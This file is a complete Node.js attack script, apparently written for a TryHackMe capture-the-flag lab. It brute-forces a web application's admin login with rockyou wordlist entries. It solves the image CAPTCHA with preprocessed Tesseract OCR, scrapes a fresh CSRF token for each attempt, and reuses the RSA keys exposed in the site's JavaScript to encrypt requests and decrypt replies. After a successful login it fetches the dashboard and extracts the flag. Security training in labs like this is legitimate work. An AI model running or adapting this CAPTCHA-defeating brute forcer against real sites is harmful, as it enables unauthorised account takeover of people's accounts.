#!/usr/bin/env node
const fs = require("fs");
const os = require("os");
const path = require("path");
const zlib = require("zlib");
const crypto = require("crypto");
const { execFileSync } = require("child_process");

const BASE = process.env.TARGET || "http://10.48.176.45";
const USERNAME = "admin";
const ROCKYOU = "/Users/stark/pentester/rockyou.txt";
const WORDLIST_LIMIT = 100;
const MAX_CAPTCHA_RETRIES = 6;
const PGM = path.join(process.cwd(), ".cap.pgm");

const cookies = {};
function cookieHeader() {
  return Object.entries(cookies).map(([k, v]) => `${k}=${v}`).join("; ");
}
function storeCookies(res) {
  const list = typeof res.headers.getSetCookie === "function"
    ? res.headers.getSetCookie()
    : (res.headers.get("set-cookie") ? [res.headers.get("set-cookie")] : []);
  for (const c of list) {
    const m = c.match(/^([^=]+)=([^;]*)/);
    if (m) cookies[m[1].trim()] = m[2].trim();
  }
}

async function getText(url) {
  const res = await fetch(url, { headers: { Cookie: cookieHeader() } });
  storeCookies(res);
  const buf = Buffer.from(await res.arrayBuffer());
  return { status: res.status, buf, text: buf.toString("utf8") };
}

// ---- PNG decode (8-bit RGB/RGBA) ----
function decodePng(buf) {
  if (buf.slice(0, 8).toString("latin1") !== "\x89PNG\r\n\x1a\n") throw new Error("not png");
  let i = 8, idat = [], w, h, ct;
  while (i < buf.length) {
    const len = buf.readUInt32BE(i);
    const type = buf.slice(i + 4, i + 8).toString("latin1");
    const data = buf.slice(i + 8, i + 8 + len);
    i += 12 + len;
    if (type === "IHDR") { w = data.readUInt32BE(0); h = data.readUInt32BE(4); ct = data[9]; }
    else if (type === "IDAT") idat.push(data);
    else if (type === "IEND") break;
  }
  const raw = zlib.inflateSync(Buffer.concat(idat));
  const ch = { 0: 1, 2: 3, 4: 2, 6: 4 }[ct];
  const stride = w * ch;
  const out = Buffer.alloc(h * stride);
  let prev = Buffer.alloc(stride);
  let p = 0;
  const paeth = (a, b, c) => {
    const pp = a + b - c, pa = Math.abs(pp - a), pb = Math.abs(pp - b), pc = Math.abs(pp - c);
    return pa <= pb && pa <= pc ? a : pb <= pc ? b : c;
  };
  for (let y = 0; y < h; y++) {
    const f = raw[p++];
    const line = Buffer.from(raw.slice(p, p + stride));
    p += stride;
    for (let x = 0; x < stride; x++) {
      const a = x >= ch ? line[x - ch] : 0;
      const b = prev[x];
      const c = x >= ch ? prev[x - ch] : 0;
      if (f === 1) line[x] = (line[x] + a) & 255;
      else if (f === 2) line[x] = (line[x] + b) & 255;
      else if (f === 3) line[x] = (line[x] + ((a + b) >> 1)) & 255;
      else if (f === 4) line[x] = (line[x] + paeth(a, b, c)) & 255;
    }
    line.copy(out, y * stride);
    prev = line;
  }
  return { w, h, ch, gray: toGray(out, w, h, ch) };
}
function toGray(buf, w, h, ch) {
  const g = new Float64Array(w * h);
  for (let y = 0; y < h; y++) {
    for (let x = 0; x < w; x++) {
      const o = (y * w + x) * ch;
      g[y * w + x] = ch >= 3
        ? (buf[o] * 299 + buf[o + 1] * 587 + buf[o + 2] * 114) / 1000
        : buf[o];
    }
  }
  return g;
}

// ---- Preprocess: crop to ink bbox, upscale, binarize, write PGM ----
function writePgm(img) {
  const header = Buffer.from(`P5\n${img.w} ${img.h}\n255\n`, "latin1");
  fs.writeFileSync(PGM, Buffer.concat([header, Buffer.from(img.data)]));
}
function prepCaptcha(pngBuf, scale = 8) {
  const { w, h, gray } = decodePng(pngBuf);
  let x0 = w, y0 = h, x1 = -1, y1 = -1;
  for (let y = 0; y < h; y++)
    for (let x = 0; x < w; x++)
      if (gray[y * w + x] < 128) {
        if (x < x0) x0 = x; if (x > x1) x1 = x;
        if (y < y0) y0 = y; if (y > y1) y1 = y;
      }
  if (x1 < 0) return null;
  const m = 4;
  x0 = Math.max(0, x0 - m); y0 = Math.max(0, y0 - m);
  x1 = Math.min(w - 1, x1 + m); y1 = Math.min(h - 1, y1 + m);
  const cw = x1 - x0 + 1, chh = y1 - y0 + 1, pad = 20;
  const W = cw * scale + pad * 2, H = chh * scale + pad * 2;
  const data = Buffer.alloc(W * H, 255);
  for (let y = 0; y < H; y++) {
    const py = (y - pad) / scale;
    for (let x = 0; x < W; x++) {
      const px = (x - pad) / scale;
      if (px < 0 || py < 0 || px >= cw - 1 || py >= chh - 1) continue;
      const ix = Math.floor(px), iy = Math.floor(py);
      const fx = px - ix, fy = py - iy;
      const a = gray[(y0 + iy) * w + (x0 + ix)];
      const b = gray[(y0 + iy) * w + (x0 + ix + 1)];
      const c = gray[(y0 + iy + 1) * w + (x0 + ix)];
      const d = gray[(y0 + iy + 1) * w + (x0 + ix + 1)];
      const v = a * (1 - fx) * (1 - fy) + b * fx * (1 - fy) + c * (1 - fx) * fy + d * fx * fy;
      data[y * W + x] = v < 128 ? 0 : 255;
    }
  }
  return { w: W, h: H, data };
}

const WHITELIST = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
function runTesseract(psm) {
  try {
    const out = execFileSync("tesseract", [
      PGM, "stdout", "--oem", "1", "--psm", String(psm),
      "-c", `tessedit_char_whitelist=${WHITELIST}`,
    ], { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"] });
    return out.replace(/[^A-Z0-9]/g, "");
  } catch (e) {
    return "";
  }
}
function ocrCaptcha(pngBuf) {
  const img = prepCaptcha(pngBuf, 8);
  if (!img) return "";
  writePgm(img);
  const votes = {};
  for (const psm of [8, 7, 13, 6]) {
    const s = runTesseract(psm);
    if (s.length >= 4 && s.length <= 6) votes[s] = (votes[s] || 0) + 1;
  }
  try { fs.unlinkSync(PGM); } catch {}
  const best = Object.entries(votes).sort((a, b) => b[1] - a[1])[0];
  return best ? best[0] : "";
}

// ---- Crypto ----
function parseKeys(js) {
  const pub = js.match(/serverPublicKey\s*=\s*`([\s\S]*?)`/)[1];
  const priv = js.match(/clientPrivateKey\s*=\s*`([\s\S]*?)`/)[1];
  return { pub, priv };
}
function encrypt(plain, pub) {
  return crypto.publicEncrypt(
    { key: pub, padding: crypto.constants.RSA_PKCS1_PADDING },
    Buffer.from(plain)
  ).toString("base64");
}
function decrypt(b64, priv) {
  try {
    return crypto.privateDecrypt(
      { key: priv, padding: crypto.constants.RSA_PKCS1_PADDING },
      Buffer.from(b64, "base64")
    ).toString("utf8");
  } catch {
    return "DECRYPT_FAILED";
  }
}

async function freshPage() {
  const index = await getText(`${BASE}/`);
  const m = index.text.match(/name="csrf_token"[^>]*value="([^"]+)"/) ||
            index.text.match(/id="csrf_token"[^>]*value="([^"]+)"/);
  return m ? m[1] : null;
}

async function attempt(password, keys) {
  const csrf = await freshPage();
  if (!csrf) return { kind: "error", msg: "no csrf" };
  const cap = await getText(`${BASE}/captcha.php`);
  const ocr = ocrCaptcha(cap.buf);
  if (!ocr) return { kind: "captcha", msg: "ocr empty" };

  const params = new URLSearchParams();
  params.append("action", "login");
  params.append("csrf_token", csrf);
  params.append("username", USERNAME);
  params.append("password", password);
  params.append("captcha_input", ocr);
  const enc = encrypt(params.toString(), keys.pub);

  const res = await fetch(`${BASE}/server.php`, {
    method: "POST",
    headers: { "Content-Type": "application/json", Cookie: cookieHeader() },
    body: JSON.stringify({ data: enc }),
  });
  storeCookies(res);
  const j = await res.json().catch(() => ({}));
  if (!j.data) return { kind: "error", msg: `no data (${res.status})`, ocr };
  const dec = decrypt(j.data, keys.priv);
  if (dec.includes("Login successful")) return { kind: "success", msg: dec, ocr };
  if (dec.includes("Login failed")) return { kind: "wrong", msg: dec, ocr };
  if (dec.includes("CAPTCHA") || dec.includes("captcha")) return { kind: "captcha", msg: dec, ocr };
  if (dec.includes("CSRF")) return { kind: "captcha", msg: dec, ocr };
  return { kind: "error", msg: dec, ocr };
}

(async () => {
  const words = fs.readFileSync(ROCKYOU, "utf8").split(/\r?\n/).slice(0, WORDLIST_LIMIT);
  const script = await getText(`${BASE}/script.js`);
  const keys = parseKeys(script.text);
  console.log(`[*] Loaded ${words.length} passwords; targeting ${BASE}`);

  for (let idx = 0; idx < words.length; idx++) {
    const password = words[idx];
    if (!password) continue;
    for (let r = 0; r < MAX_CAPTCHA_RETRIES; r++) {
      let res;
      try { res = await attempt(password, keys); }
      catch (e) { res = { kind: "error", msg: String(e) }; }
      if (res.kind === "success") {
        console.log(`\n[+] SUCCESS  line ${idx + 1}  password="${password}"  captcha=${res.ocr}`);
        console.log(`[+] Server: ${res.msg}`);
        const dash = await getText(`${BASE}/dashboard.php`);
        const flag = (dash.text.match(/THM\{[^}]+\}/) || dash.text.match(/flag[^<]*[:=]\s*([^<\s]+)/i) || [])[0];
        console.log(`[+] FLAG: ${flag || "(see dashboard body)"}`);
        if (!flag) console.log(dash.text.slice(0, 2000));
        process.exit(0);
      }
      if (res.kind === "wrong") {
        console.log(`[-] ${idx + 1}/${words.length} ${password} -> wrong (captcha=${res.ocr || "?"})`);
        break;
      }
      // captcha/error -> retry same password with a fresh page
      console.log(`[~] ${idx + 1} ${password} -> retry (${res.kind}: ${res.msg}${res.ocr ? `, ocr=${res.ocr}` : ""})`);
    }
  }
  console.log("[!] Password not found in first 100 entries.");
  process.exit(1);
})();
